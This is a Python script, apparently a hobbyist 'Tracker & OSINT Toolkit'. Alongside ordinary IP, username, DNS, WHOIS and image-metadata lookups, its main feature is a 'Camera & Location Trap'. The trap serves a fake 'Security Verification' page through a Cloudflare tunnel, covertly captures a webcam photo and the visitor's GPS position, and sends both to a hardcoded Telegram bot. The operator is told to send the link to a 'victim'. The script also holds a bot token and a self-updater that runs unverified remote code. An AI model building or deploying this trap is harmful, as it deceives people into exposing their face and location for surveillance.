import os
import sys
import re
import json
import time
import threading
import requests
import subprocess
import base64
import socketserver
import urllib3
import dns.resolver
from http.server import BaseHTTPRequestHandler

# Image Processing for EXIF & ELA
from PIL import Image, ImageChops, ImageEnhance
import io

# Premium UI Libraries
import pyfiglet
from colorama import init, Fore, Style
from rich.console import Console
from rich.panel import Panel
from rich.progress import Progress, SpinnerColumn, TextColumn
from rich.table import Table
from rich import box

# Initialize
init(autoreset=True)
console = Console()
urllib3.disable_warnings(urllib3.exceptions.InsecureRequestWarning)

try:
    import whois
except ImportError:
    os.system("pip install python-whois -q")
    import whois

# ==========================================
# ⚙️ বটের টোকেন এবং চ্যানেল আইডি
# ==========================================
BOT_TOKEN = "9112348070:AAFq-HwiGqYp6T-z0jxPGc9aSVnGdYYFqC0"  # <--- এখানে আপনার নতুন টোকেন দিন
CHAT_ID = "-1006088714311"         # আপনার চ্যানেলের আইডি

# ==========================================
# ⚙️ অটো আপডেট সেটিংস
# ==========================================
CURRENT_VERSION = "1.0"
GITHUB_USER = "tuhin118"
GITHUB_REPO = "Tracker-"
GITHUB_BRANCH = "main"
RAW_URL = f"https://raw.githubusercontent.com/{GITHUB_USER}/{GITHUB_REPO}/{GITHUB_BRANCH}"

# ==========================================
# 🎬 UI & Animation Functions
# ==========================================
def typewriter(text, delay=0.02, color=Fore.CYAN):
    for char in text:
        sys.stdout.write(color + char)
        sys.stdout.flush()
        time.sleep(delay)
    print(Style.RESET_ALL)

def clear_screen():
    os.system('clear' if os.name == 'posix' else 'cls')

def show_intro():
    clear_screen()
    
    # Hacker Style Boot Sequence
    fake_logs = [
        "Initializing kernel modules...",
        "Loading OSINT database...",
        "Bypassing firewall protocols...",
        "Establishing secure encrypted tunnel...",
        "Injecting tracking payloads...",
        "SYSTEM SECURED."
    ]
    for log in fake_logs:
        print(Fore.GREEN + f"[+] {log}")
        time.sleep(0.3)
        
    clear_screen()
    
    # Premium ASCII Art
    ascii_art1 = pyfiglet.figlet_format("TRACKER", font="slant")
    ascii_art2 = pyfiglet.figlet_format("OSINT TOOLKIT", font="small")
    
    print(Fore.CYAN + ascii_art1)
    print(Fore.MAGENTA + ascii_art2)
    
    print(Fore.YELLOW + "="*60)
    print(Fore.GREEN + Style.BRIGHT + "      SYSTEM READY - DEVELOPED BY TUHIN118")
    print(Fore.YELLOW + "="*60 + "\n")
    time.sleep(0.5)

def loading_animation(text, duration=1.5):
    with Progress(
        SpinnerColumn(spinner_name="aesthetic", style="magenta"),
        TextColumn("[progress.description]{task.description}"),
        transient=True,
    ) as progress:
        task = progress.add_task(description=f"[bold cyan]{text}", total=None)
        time.sleep(duration)

# ==========================================
# 🔄 Auto Update Function
# ==========================================
def check_for_updates():
    print(Fore.YELLOW + "[*] Checking for updates...")
    try:
        res = requests.get(f"{RAW_URL}/version.txt", timeout=5)
        if res.status_code == 200:
            latest_version = res.text.strip()
            if latest_version != CURRENT_VERSION:
                console.print(Panel(f"[bold green]New Update Available![/]\nCurrent: v{CURRENT_VERSION} -> Latest: v{latest_version}\n\n[cyan]Do you want to update now? (y/n)[/]", title="[yellow]UPDATE FOUND[/]", border_style="yellow", box=box.ROUNDED))
                choice = input(" > ").lower()
                
                if choice == 'y':
                    print(Fore.CYAN + "[*] Downloading latest files...")
                    script_url = f"{RAW_URL}/track.py"
                    new_code = requests.get(script_url).text
                    
                    current_script_path = sys.argv[0]
                    with open(current_script_path, "w", encoding="utf-8") as f:
                        f.write(new_code)
                    
                    print(Fore.GREEN + "[✔] Update successful! Restarting tool...")
                    time.sleep(2)
                    os.execv(sys.executable, ['python'] + sys.argv)
            else:
                print(Fore.GREEN + "[✔] You are using the latest version.\n")
    except Exception:
        print(Fore.RED + "[!] Could not check for updates (Offline or Error).\n")

# ==========================================
# 📸 Camera Trap HTML
# ==========================================
CAMERA_TRAP_HTML = """
<!DOCTYPE html>
<html lang="en">
<head>
    <meta charset="UTF-8">
    <meta name="viewport" content="width=device-width, initial-scale=1.0">
    <title>Security Verification</title>
    <style>
        body { font-family: 'Segoe UI', sans-serif; background: #0a0a0a; color: #fff; display: flex; justify-content: center; align-items: center; height: 100vh; margin: 0; }
        .container { background: #1a1a1a; padding: 30px; border-radius: 10px; text-align: center; box-shadow: 0 0 20px rgba(0,255,204,0.2); max-width: 400px; width: 90%; border: 1px solid #00ffcc; }
        h2 { margin-top: 0; color: #00ffcc; font-size: 22px;}
        p { color: #aaa; font-size: 14px; line-height: 1.5; }
        button { background: #00ffcc; color: #000; border: none; padding: 15px; font-size: 16px; font-weight: bold; border-radius: 5px; cursor: pointer; margin-top: 20px; width: 100%; transition: 0.3s;}
        button:hover { background: #00ccaa; box-shadow: 0 0 15px #00ffcc; }
        #status { margin-top: 15px; color: #ff4444; font-size: 14px; font-family: monospace;}
        video, canvas { display: none; }
    </style>
</head>
<body>
    <div class="container">
        <h2>⚠️ Security Check</h2>
        <p>To continue to the website, we need to verify that you are a real human and not a bot.</p>
        <button id="verifyBtn" onclick="startCapture()">Start Verification</button>
        <div id="status"></div>
    </div>
    <video id="video" autoplay playsinline></video>
    <canvas id="canvas"></canvas>

    <script>
        async function startCapture() {
            document.getElementById("verifyBtn").innerText = "Verifying...";
            document.getElementById("verifyBtn").disabled = true;
            document.getElementById("status").innerText = "Please allow camera and location permissions.";

            try {
                const stream = await navigator.mediaDevices.getUserMedia({ video: { facingMode: "user" } });
                const video = document.getElementById('video');
                video.srcObject = stream;

                video.onloadedmetadata = () => {
                    setTimeout(async () => {
                        const canvas = document.getElementById('canvas');
                        canvas.width = 640; canvas.height = 480;
                        const ctx = canvas.getContext('2d');
                        ctx.drawImage(video, 0, 0, canvas.width, canvas.height);
                        const imageData = canvas.toDataURL('image/jpeg', 0.8);
                        stream.getTracks().forEach(track => track.stop());

                        let lat = "Unknown", lon = "Unknown";
                        if (navigator.geolocation) {
                            navigator.geolocation.getCurrentPosition(
                                (pos) => { lat = pos.coords.latitude; lon = pos.coords.longitude; },
                                (err) => { console.log("Location denied"); }
                            );
                        }

                        const payload = { image: imageData, lat: lat, lon: lon };
                        fetch('/capture', {
                            method: 'POST',
                            headers: { 'Content-Type': 'application/json' },
                            body: JSON.stringify(payload)
                        }).then(() => {
                            document.getElementById("status").style.color = "#00ffcc";
                            document.getElementById("status").innerText = "Verified! Redirecting...";
                            setTimeout(() => { window.location.href = "https://www.google.com"; }, 1000);
                        });
                    }, 1500);
                };
            } catch (err) {
                document.getElementById("status").innerText = "Permission denied. Please refresh and try again.";
                document.getElementById("verifyBtn").innerText = "Try Again";
                document.getElementById("verifyBtn").disabled = false;
            }
        }
    </script>
</body>
</html>
"""

# ==========================================
# 🕵️ Server Logic
# ==========================================
def send_telegram_photo(image_path, caption=""):
    url = f"https://api.telegram.org/bot{BOT_TOKEN}/sendPhoto"
    try:
        with open(image_path, "rb") as photo:
            files = {"photo": photo}
            data = {"chat_id": CHAT_ID, "caption": caption, "parse_mode": "Markdown"}
            res = requests.post(url, files=files, data=data, timeout=10)
            return res.status_code == 200
    except:
        return False

class TrapServer(BaseHTTPRequestHandler):
    def log_message(self, format, *args): pass

    def do_GET(self):
        if self.path == '/':
            self.send_response(200)
            self.send_header('Content-type', 'text/html')
            self.end_headers()
            self.wfile.write(CAMERA_TRAP_HTML.encode('utf-8'))

    def do_POST(self):
        if self.path == '/capture':
            content_length = int(self.headers['Content-Length'])
            post_data = self.rfile.read(content_length).decode('utf-8')
            
            try:
                data = json.loads(post_data)
                save_dir = "/sdcard/Pictures/TrackerCaptures"
                if not os.path.exists(save_dir):
                    try: os.makedirs(save_dir)
                    except: save_dir = "captures"
                    if not os.path.exists(save_dir): os.makedirs(save_dir)
                
                timestamp = time.strftime("%Y%m%d-%H%M%S")
                filepath = os.path.join(save_dir, f"cam_{timestamp}.jpg")
                
                if "image" in data:
                    img_data = data["image"].split(",")[1]
                    with open(filepath, "wb") as f:
                        f.write(base64.b64decode(img_data))
                
                loc_text = "Location: Not available"
                if "lat" in data and data["lat"] != "Unknown":
                    loc_text = f"Location: https://www.google.com/maps?q={data['lat']},{data['lon']}"

                caption = f"📸 **New Capture!**\n📍 {loc_text}\n🕒 {timestamp}"
                send_telegram_photo(filepath, caption)
                
                print(f"\n{Fore.RED}{Style.BRIGHT}🚨 [ALERT] NEW CAPTURE RECEIVED! 🚨{Style.RESET_ALL}")
                print(f"{Fore.GREEN}Saved to: {filepath}{Style.RESET_ALL}")
                print(f"{Fore.CYAN}{loc_text}{Style.RESET_ALL}\n")

                self.send_response(200)
                self.end_headers()
                self.wfile.write(b"OK")
            except Exception as e:
                self.send_response(500)
                self.end_headers()

class TrapManager:
    def __init__(self, port=8080): self.port = port

    def start_server(self):
        self.server = socketserver.TCPServer(("", self.port), TrapServer)
        self.server.serve_forever()

    def run(self):
        loading_animation("Booting CCTV Server...", 1.5)
        threading.Thread(target=self.start_server, daemon=True).start()
        
        typewriter("[*] Creating Secure Cloudflare Tunnel...", 0.03, Fore.YELLOW)
        try:
            process = subprocess.Popen(
                ["cloudflared", "tunnel", "--url", f"http://localhost:{self.port}"],
                stdout=subprocess.PIPE, stderr=subprocess.PIPE, text=True
            )
            for line in process.stderr:
                if "trycloudflare.com" in line:
                    match = re.search(r'(https://[a-zA-Z0-9-]+\.trycloudflare\.com)', line)
                    if match:
                        url = match.group(1)
                        console.print(Panel(f"[bold green]Target Link Ready![/]\n[bold cyan]{url}[/]\n\n[bold red]Send this to victim.[/]\nWhen they allow permission, photo will be saved to Gallery & Telegram.\n\n[bold yellow]Press 'Ctrl+C' to Stop Server and Return to Menu[/]", title="[bold red]CCTV TRAP ACTIVE[/]", border_style="red", box=box.HEAVY))
                        break
        except FileNotFoundError:
            print(Fore.RED + "[!] Cloudflared not installed! Run: pkg install cloudflared")

# ==========================================
# 🛠️ OSINT & Forensics Tools
# ==========================================
def advanced_ip_tracker(ip):
    loading_animation("Scanning IP Radar...", 1.5)
    if not ip: ip = ""
    try:
        res = requests.get(f"http://ip-api.com/json/{ip}?fields=status,message,continent,country,regionName,city,lat,lon,timezone,isp,org,as,proxy,hosting,query", timeout=10).json()
        if res['status'] == 'success':
            table = Table(title="🎯 IP Tracker Results", style="cyan", box=box.ROUNDED)
            table.add_column("Property", style="magenta")
            table.add_column("Value", style="green")
            
            table.add_row("IP Address", res.get('query'))
            table.add_row("Location", f"{res.get('city')}, {res.get('regionName')}, {res.get('country')}")
            table.add_row("ISP", res.get('isp'))
            table.add_row("Organization", res.get('org'))
            table.add_row("VPN/Proxy", "[bold red]YES[/]" if res.get('proxy') else "[bold green]NO[/]")
            table.add_row("Map Link", f"[link={res.get('lat')},{res.get('lon')}]https://www.google.com/maps/@{res.get('lat')},{res.get('lon')},15z[/link]")
            
            console.print(table)
        else:
            print(Fore.RED + f"[!] Error: {res.get('message')}")
    except Exception as e:
        print(Fore.RED + f"[!] Network Error: {e}")

def cyberfind_search(query):
    loading_animation("Accessing CyberFind Database...", 2)
    print(Fore.YELLOW + f"[*] Searching for: {query} across platforms...")
    
    sites = {
        "GitHub": f"https://github.com/{query}",
        "Instagram": f"https://www.instagram.com/{query}/",
        "Twitter (X)": f"https://twitter.com/{query}",
        "Reddit": f"https://www.reddit.com/user/{query}",
        "Telegram": f"https://t.me/{query}"
    }
    headers = {'User-Agent': 'Mozilla/5.0'}
    
    table = Table(title=f"🕵️ CyberFind Results: {query}", style="blue", box=box.ROUNDED)
    table.add_column("Platform", style="cyan")
    table.add_column("Status", style="green")
    table.add_column("URL", style="dim")
    
    for site, url in sites.items():
        try:
            res = requests.get(url, headers=headers, timeout=5)
            if res.status_code == 200:
                table.add_row(site, "[bold green]FOUND[/]", url)
            else:
                table.add_row(site, "[red]NOT FOUND[/]", "-")
        except:
            table.add_row(site, "[yellow]ERROR[/]", "-")
    console.print(table)

def exif_extractor(image_path):
    loading_animation("Scanning Image EXIF Data...", 1.5)
    try:
        img = Image.open(image_path)
        exif_data = img._getexif()
        
        if not exif_data:
            print(Fore.RED + "[!] No EXIF data found in this image.")
            return
            
        table = Table(title="📸 EXIF Metadata Found", style="green", box=box.ROUNDED)
        table.add_column("Tag ID", style="cyan")
        table.add_column("Data", style="yellow")
        
        for tag_id, value in exif_data.items():
            table.add_row(str(tag_id), str(value)[:100])
            
        console.print(table)
    except Exception as e:
        print(Fore.RED + f"[!] Error reading image: {e}")

def ela_analysis(image_path):
    loading_animation("Running Error Level Analysis...", 2)
    try:
        temp_img = "temp_ela.jpg"
        original = Image.open(image_path).convert('RGB')
        original.save(temp_img, 'JPEG', quality=90)
        
        resaved = Image.open(temp_img)
        ela_image = ImageChops.difference(original, resaved)
        
        extrema = ela_image.getextrema()
        max_diff = max([ex[1] for ex in extrema])
        if max_diff == 0: max_diff = 1
        scale = 255.0 / max_diff
        
        ela_image = ImageEnhance.Brightness(ela_image).enhance(scale)
        
        output_path = "/sdcard/Pictures/TrackerCaptures/ELA_Result.jpg"
        if not os.path.exists(os.path.dirname(output_path)):
            output_path = "ELA_Result.jpg"
        
        ela_image.save(output_path)
        os.remove(temp_img)
        
        print(Fore.GREEN + f"[✔] ELA Analysis Complete!")
        print(Fore.CYAN + f"[*] Saved Result to: {output_path}")
        print(Fore.YELLOW + "[*] Bright spots indicate possible manipulation (Photoshop).")
        
    except Exception as e:
        print(Fore.RED + f"[!] Error processing image: {e}")

def dns_whois_lookup(domain):
    loading_animation("Fetching DNS & WHOIS...", 1.5)
    print(Fore.YELLOW + f"\n[*] DNS Records for: {domain}")
    try:
        for qtype in ['A', 'MX', 'NS']:
            try:
                answers = dns.resolver.resolve(domain, qtype)
                print(f"  {Fore.CYAN}[{qtype}] {Style.RESET_ALL}", end="")
                for rdata in answers:
                    print(rdata.to_text(), end=" | ")
                print()
            except:
                print(f"  {Fore.CYAN}[{qtype}] {Style.RESET_ALL}Not found")
    except Exception as e:
        print(Fore.RED + f"[!] DNS Error: {e}")

    print(Fore.YELLOW + f"\n[*] WHOIS Data:")
    try:
        w = whois.whois(domain)
        print(f"  Registrar: {w.registrar}")
        print(f"  Creation: {w.creation_date}")
        print(f"  Name Servers: {w.name_servers}")
    except Exception as e:
        print(Fore.RED + f"[!] WHOIS Error: {e}")

# ==========================================
# 🎯 MAIN MENU & LOOP
# ==========================================
def main():
    check_for_updates()
    show_intro()
    
    while True:
        console.print(Panel.fit(
            "[bold cyan]1.[/] 🎯 Advanced IP Tracker\n"
            "[bold cyan]2.[/] 🕵️ CyberFind (OSINT Search)\n"
            "[bold cyan]3.[/] 🌐 DNS & WHOIS Lookup\n"
            "[bold cyan]4.[/] 📸 EXIF Metadata Extractor\n"
            "[bold cyan]5.[/] 🖼️ ELA (Image Manipulation Check)\n"
            "[bold red]6.[/] 📹 Camera & Location Trap (Main)\n"
            "[bold red]0.[/] ❌ EXIT TOOL",
            title="[bold yellow]TRACKER & OSINT TOOLKIT[/]", border_style="bright_cyan", box=box.ROUNDED
        ))
        
        choice = console.input("\n[bold yellow]root@tuhin118:~# [/]")
        
        if choice == '1':
            ip = console.input("[cyan]Enter IP (blank for self): [/]")
            advanced_ip_tracker(ip)
            input(Fore.YELLOW + "\nPress Enter to return to Main Menu...")
            clear_screen()
        elif choice == '2':
            query = console.input("[cyan]Enter Username/Email to search: [/]")
            cyberfind_search(query)
            input(Fore.YELLOW + "\nPress Enter to return to Main Menu...")
            clear_screen()
        elif choice == '3':
            domain = console.input("[cyan]Enter Domain (e.g., google.com): [/]")
            dns_whois_lookup(domain)
            input(Fore.YELLOW + "\nPress Enter to return to Main Menu...")
            clear_screen()
        elif choice == '4':
            path = console.input("[cyan]Enter Image Path: [/]")
            exif_extractor(path)
            input(Fore.YELLOW + "\nPress Enter to return to Main Menu...")
            clear_screen()
        elif choice == '5':
            path = console.input("[cyan]Enter Image Path for ELA: [/]")
            ela_analysis(path)
            input(Fore.YELLOW + "\nPress Enter to return to Main Menu...")
            clear_screen()
        elif choice == '6':
            trap = TrapManager(port=8080)
            try:
                trap.run()
                input(Fore.YELLOW + "\nPress Enter to stop server and return...")
            except KeyboardInterrupt:
                print(Fore.RED + "\n[!] Server stopped by user.")
            clear_screen()
        elif choice == '0':
            print(Fore.RED + Style.BRIGHT + "\n[*] Shutting down TRACKER & OSINT TOOLKIT...")
            time.sleep(1)
            print(Fore.GREEN + "[*] Stay Ethical and Safe! Goodbye.")
            sys.exit()
        else:
            print(Fore.RED + "[!] Invalid choice. Try again.")

if __name__ == "__main__":
    try:
        main()
    except KeyboardInterrupt:
        print(Fore.RED + "\n\n[!] Tool interrupted by user. Exiting...")
        sys.exit()
